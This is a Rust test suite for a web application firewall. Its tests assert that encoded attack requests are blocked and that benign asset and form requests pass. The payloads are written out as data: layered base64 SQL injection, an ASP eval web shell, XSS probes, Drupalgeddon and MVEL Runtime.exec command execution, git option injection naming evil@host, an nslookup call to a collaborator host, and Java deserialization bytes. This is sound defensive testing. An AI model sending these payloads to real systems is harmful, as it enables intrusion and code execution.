use super::*;

#[test]
fn key_only_b64_sqli_and_double_exec_extension_block() {
    // Key-only b64 onion (86/bf): the entire SQLi payload rides in a
    // 564B parameter name — base64 wrapping `%2528select extractvalue…`,
    // which is itself double percent encoding. The key must clear the
    // old 512-byte scan gate and ride the same b64 unwrap as values.
    let e = strict_engine();
    let v = e.inspect(&req(
        "GET",
        "/",
        // spellchecker:off — base64 wire text, not prose
        concat!(
            "JTI1MjhzZWxlY3QlMjUyMGV4dHJhY3R2YWx1ZSUyNTI4eG1sdHlwZSUyNTI4",
            "JTI1MjclMjUzQyUyNTNGeG1sJTI1MjB2ZXJzaW9uJTI1M0QlMjUyMjEuMCUy",
            "NTIyJTI1MjBlbmNvZGluZyUyNTNEJTI1MjJVVEYtOCUyNTIyJTI1M0YlMjUz",
            "RSUyNTNDJTI1MjFET0NUWVBFJTI1MjByb290JTI1MjAlMjU1QiUyNTIwJTI1",
            "M0MlMjUyMUVOVElUWSUyNTIwJTI1MjUlMjUyMHZhcG90JTI1MjBTWVNURU0l",
            "MjUyMCUyNTIyJTI1MjclMjU3QyUyNTdDJTI1MjhzZWxlY3QlMjUyMHZlcnNp",
            "b24lMjUyMGZyb20lMjUyMHYlMjUyNGluc3RhbmNlJTI1MjklMjU3QyUyNTdD",
            "JTI1MjdCdXJwJTI1MkYlMjUyMiUyNTNFJTI1MjV2YXBvdCUyNTNCJTI1NUQl",
            "MjUzRSUyNTI3JTI1MjklMjUyQyUyNTI3JTI1MkZsJTI1MjclMjUyOSUyNTIw",
            "ZnJvbSUyNTIwZHVhbCUyNTI5"
        ),
        // spellchecker:on
    ));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    // image suffix camouflaging the executable handler.
    let v = e.inspect(&req("GET", "/uploadfiles/apache.php.jpeg", ""));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);

    // Form-array parameter names (`subPayType[deduct][]`, the Tencent
    // billing family): bare chained indexes on the new form-key scan
    // surface must not ride the js-call shape.
    let e = strict_engine();
    let mut r = req("POST", "/cgi/v2/transactions/getListV2", "");
    r.headers.push((
        "Content-Type".into(),
        "application/x-www-form-urlencoded".into(),
    ));
    r.body = Some(bytes::Bytes::from(
        b"subPayType%5Bdeduct%5D%5B%5D=panshi&subPayType%5Breturn%5D%5B%5D=trade&payType%5B%5D=all".to_vec(),
    ));
    let v = e.inspect(&r);
    assert_ne!(v.action, WafAction::Block, "details: {}", v.details);

    // Quoted bracket-chain riding as a form key stays blocked
    // (`this['constructor']['constructor']` prototype-pollution prep).
    let mut r = req("POST", "/api/render", "");
    r.headers.push((
        "Content-Type".into(),
        "application/x-www-form-urlencoded".into(),
    ));
    r.body = Some(bytes::Bytes::from(
        b"this%5B%27constructor%27%5D%5B%27constructor%27%5D=payload".to_vec(),
    ));
    let v = e.inspect(&r);
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);

    // Ordinary asset paths stay untouched.
    let v = e.inspect(&req("GET", "/static/app.min.js", ""));
    assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    let v = e.inspect(&req("GET", "/assets/logo.png", ""));
    assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    // webpack DLL bundle naming (`vendor.dll.js`) is standard build
    // output, not an upload-bypass tail — desktop-binary extensions stay
    // out of the dangerous set.
    let v = e.inspect(&req(
        "GET",
        "/store/activity/public/vendor.fee62103.dll.js",
        "",
    ));
    assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn drupal_render_key_form_rce_blocks() {
    // Drupalgeddon render-array keys (`mail[#post_render][]=exec`,
    // ff/fb): the `#`-prefixed property key is the attack carrier, not
    // the bare bracket chain the old js-call shape happened to catch.
    let e = strict_engine();
    let mut r = req("POST", "/user/register?ajax_form=1", "");
    r.headers.push((
        "Content-Type".into(),
        "application/x-www-form-urlencoded".into(),
    ));
    r.body = Some(bytes::Bytes::from(
        b"form_id=user_register_form&mail%5B%23post_render%5D%5B%5D=exec&mail%5B%23markup%5D=id"
            .to_vec(),
    ));
    let v = e.inspect(&r);
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn b64_transport_control_chars_no_longer_split_sql_keywords() {
    // b64 tautology with transport padding (66b7): the decoded layer
    // carries a stray NUL glued to `OR` (`OR\0/* … */"1"="1"`) — the
    // NUL broke both the libinjection token and the `\bor\b` regex.
    // Control chars (minus \t\n\r) now become spaces before scanning.
    let e = strict_engine();
    let v = e.inspect(&req(
        "GET",
        "/",
        // spellchecker:off — base64 wire text, not prose
        "roll%20off=YWRtaU4iKSAjIGNhbGVuZGFyIApPUgAvKiANYXJlYXN0aGVtZXRhc21hbiAqLyIxIj0iMSItLQ==",
        // spellchecker:on
    ));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn quoted_b64_run_inside_json_array_unwraps() {
    // b64 hidden inside a quoted string of a larger JSON-array value
    // (a4e0 family): whole-value b64 does not apply, but the quoted run
    // extraction (Strict-only) lifts the inner layer where the
    // comment-split tautology waits.
    let e = strict_engine();
    let v = e.inspect(&req(
        "GET",
        "/",
        // spellchecker:off — base64 wire text, not prose
        "traceability=%5B%22tag%22%2C%22MSAjIGEKT1IALyogDWIgKi8iMSI9IjEiLS0%3D%22%5D",
        // spellchecker:on
    ));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn python_chr_chain_blocks() {
    // Python codepoint chain (`02d0`): `chr(97)) or 1: print
    // chr(121)+chr(101)+chr(115)` — codepoint concatenation is
    // evaluation input, never prose.
    let e = strict_engine();
    let v = e.inspect(&req(
        "GET",
        "/audit/gui_detail_view.php",
        "token=1&id=%5C&uid=%2Cchr(97))%20or%201:%20print%20chr(121)%2bchr(101)%2bchr(115)&login=admin",
    ));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn utf7_and_alert1_probes_block() {
    let e = strict_engine();
    // UTF-7 markup opener (`fda1`): `+ADw-script+AD4-prompt(1)…`.
    let v = e.inspect(&req(
        "GET",
        "/",
        "name=%2B%2Fv8+%2BADw-script%2BAD4-prompt(1)%2BADw-%2Fscript%2BAD4-",
    ));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    // Literal smoke-test probe (`4b67`).
    let v = e.inspect(&req(
        "GET",
        "/vulnerabilities/xss_r/",
        "name=%7B%7D.%22%29%29%29%3Balert(1)%2F%2F%22%3B",
    ));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn asp_one_liner_webshell_blocks() {
    // ASP one-liner (`357e`): b64 transport over `<%eval request("sb")%>`.
    let e = strict_engine();
    let v = e.inspect(&req(
        "GET",
        "/",
        "push=PCVldmFsIHJlcXVlc3QoInNiIiklPg%3D%3D",
    ));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn base64_html_entity_inner_payload_blocks() {
    // b64 transport wrapping an HTML-entity-encoded meta-refresh with a
    // javascript: target (05/4a): the b64 expansion must entity-decode
    // the inner layer so the script URI becomes visible with its tag
    // context.
    let e = engine();
    let mut form = req("POST", "/page", "");
    form.headers.push((
        "Content-Type".into(),
        "application/x-www-form-urlencoded".into(),
    ));
    form.body = Some(bytes::Bytes::from(
        concat!(
            "depreciation=PG1ldGEgaHR0cC1lcXVpdj0icmVmcmVzaCIgY29udGVudD0i",
            "MjsgdXJsPScmI3g0YTthdmFzY3JpcHQ6YWxlcnQoMSknIj4=&Submit=x",
        )
        .as_bytes()
        .to_vec(),
    ));
    let v = e.inspect(&form);
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn single_quoted_b64_sql_dict_blocks() {
    // (`710c90` family): SQL payload wrapped in a Python-dict form value
    // whose b64 run sits inside single quotes — the quoted-run gate must
    // accept matching single quotes, not only double ones.
    let v = strict_form(
        b"id=%7B%27id%27%3A+%27MCcgfHwgMj0xZTF1bmlvbiBhbGwgLyohc2VsZWN0Ki8gMSwgMiM%3D%27%7D&Submit=Submit",
    );
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn cmd_git_lua_xstream_needles_block() {
    // P12 needle widening: tight `||` DNS chain, pipe into a filesystem
    // write, git client option injection, Lua os-library escape, and
    // XStream custom-serialization XML.
    for (name, body) in [
        (
            "tight || dns chain",
            &b"ip=x||nslookup+x.BURP-COLLABORATOR-SUBDOMAIN||&Submit=Submit"[..],
        ),
        (
            "pipe into touch",
            &b"token=12312&client=ssh&ssh_priv=aaa|touch%20/tmp/success%3b"[..],
        ),
        (
            "git pager option",
            &b"query=--open-files-in-pager=touch+/tmp/success%3B"[..],
        ),
        (
            "git upload-pack option",
            &b"path=--upload-pack%3Devil%40host%3Arepo.git"[..],
        ),
        (
            "lua os escape",
            &b"script=local+_M+%3D+{}+local+os+%3D+require('os')"[..],
        ),
        (
            "xstream custom xml",
            &b"<java.util.PriorityQueue+serialization='custom'><unserializable-parents/>"[..],
        ),
    ] {
        let v = strict_form(body);
        assert_eq!(v.action, WafAction::Block, "{name}: {}", v.details);
    }
}

#[test]
fn nexus_el_probe_and_java_runtime_blocks() {
    // P13 needle widening: Unomi MVEL statement-separated `Runtime r =
    // Runtime.getRuntime(); r.exec(…)` (the chained CI-043 form never
    // occurs here), Nexus EL arithmetic probes `$\A{…}` / `$\B{…}`
    // (CVE-2020-10204 family), and the Confluence macro-preview
    // `_template` deployment-descriptor probe.
    for (name, body) in [
        (
            "unomi mvel separated exec",
            &b"{\"filters\":[{\"condition\":{\"parameterValues\":{\"\": \"script::Runtime r = Runtime.getRuntime(); r.exec(\\\"touch /tmp/mvel\\\");\"},\"type\":\"profilePropertyCondition\"}}]}"[..],
        ),
        (
            "nexus group EL probe",
            &b"{\"name\":\"internal\",\"group\":{\"memberNames\":[\"$\\\\A{233*233*233}\"]}}"[..],
        ),
        (
            "nexus extdirect EL probe",
            &b"{\"action\":\"coreui_User\",\"data\":[{\"roles\":[\"nxadmin$\\\\B{233*233}\"]}]}"[..],
        ),
        (
            "confluence _template probe",
            &b"{\"contentId\":\"786458\",\"macro\":{\"name\":\"widget\",\"params\":{\"_template\":\". /web.xml\"}}}"[..],
        ),
    ] {
        let v = strict_json(body);
        assert_eq!(v.action, WafAction::Block, "{name}: {}", v.details);
    }
}

#[test]
fn noncanonical_b64_waitfor_onion_blocks() {
    // (`a2af` family): whole-value b64 transport with non-canonical
    // trailing bits — the backend's lenient decoder unwraps it while a
    // strict decoder refuses — over a second b64 layer carrying
    // `));wAITfor` time-blindness with comment filler (no `delay`, no
    // `(` after waitfor).
    let e = strict_engine();
    let v = e.inspect(&req(
        "HEAD",
        "/x",
        concat!(
            "analogy=S1NrN2QwRkpWR1p2Y2dvdktpQnBiblJsY25CdmJHRjBaV04xY25KbGJuUjBhVzFsZW05dVpXOXdkSE5tYjJOMWMyRmliR1Z2Y21SbGNtTnZiM0prYzNWdWMzVmljMk55YVdKbENuTmxjR0Z5WVhSdmNuTmxjM05wYjI1amJHOXpaWE4wYjNKa1pYSm",
            "llV0Z1YVcxaGRHVmtaMjl2WkFvS0",
        ),
    ));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn java_serialized_magic_percent_query_blocks() {
    // (`70/62` family): raw Java ObjectStream bytes transported through a
    // percent-encoded query — the byte-restoring decoder surfaces them as
    // Latin-1 text, and the deser-shape layer must fire on the magic plus
    // the `sr` class-descriptor marker.
    let e = strict_engine();
    let v = e.inspect(&req(
        "GET",
        "/",
        concat!(
            "s=%ac%ed%00%05%73%72%00%1a%63%6f%6d%2e%63%74%2e%61%72%61%6c%65%69%69",
            "%2e%74%65%73%74%2e%50%65%72%73%6f%6e%78%70%00%00%00%01%00%62%65",
        ),
    ));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn same_profile_engines_share_the_signature_automaton() {
    let a = WafEngine::new(&WafEngineConfig::default());
    let b = WafEngine::new(&WafEngineConfig::default());
    assert!(
        std::sync::Arc::ptr_eq(&a.signatures, &b.signatures),
        "engines with the same level/stacks must share the Aho-Corasick automaton"
    );
}

#[test]
fn stack_scoped_rules_respect_configured_stacks() {
    // A Java-scoped custom rule must be inactive for an engine built
    // without the Java stack, and active once it is configured.
    let make_rule = || {
        let mut r = CompiledRule::compile(
            "JAVA-ONLY",
            "java-scoped test rule",
            r#"user_agent contains "ozilla""#,
            RuleAction::Block,
            5,
            vec![],
        )
        .unwrap();
        r.stacks = StackSet::JAVA;
        r
    };
    let without_java = WafEngine::new(&WafEngineConfig {
        mode: WafMode::Monitor,
        stacks: StackSet::GENERIC,
        rules: vec![make_rule()],
        ..Default::default()
    });
    let v = without_java.inspect(&req("GET", "/", ""));
    assert!(
        !v.matched_rules.contains(&"JAVA-ONLY".to_string()),
        "java-scoped rule must be inactive without the java stack"
    );

    let with_java = WafEngine::new(&WafEngineConfig {
        mode: WafMode::Monitor,
        stacks: StackSet::GENERIC.union(StackSet::JAVA),
        rules: vec![make_rule()],
        ..Default::default()
    });
    let v = with_java.inspect(&req("GET", "/", ""));
    assert!(v.matched_rules.contains(&"JAVA-ONLY".to_string()));
}
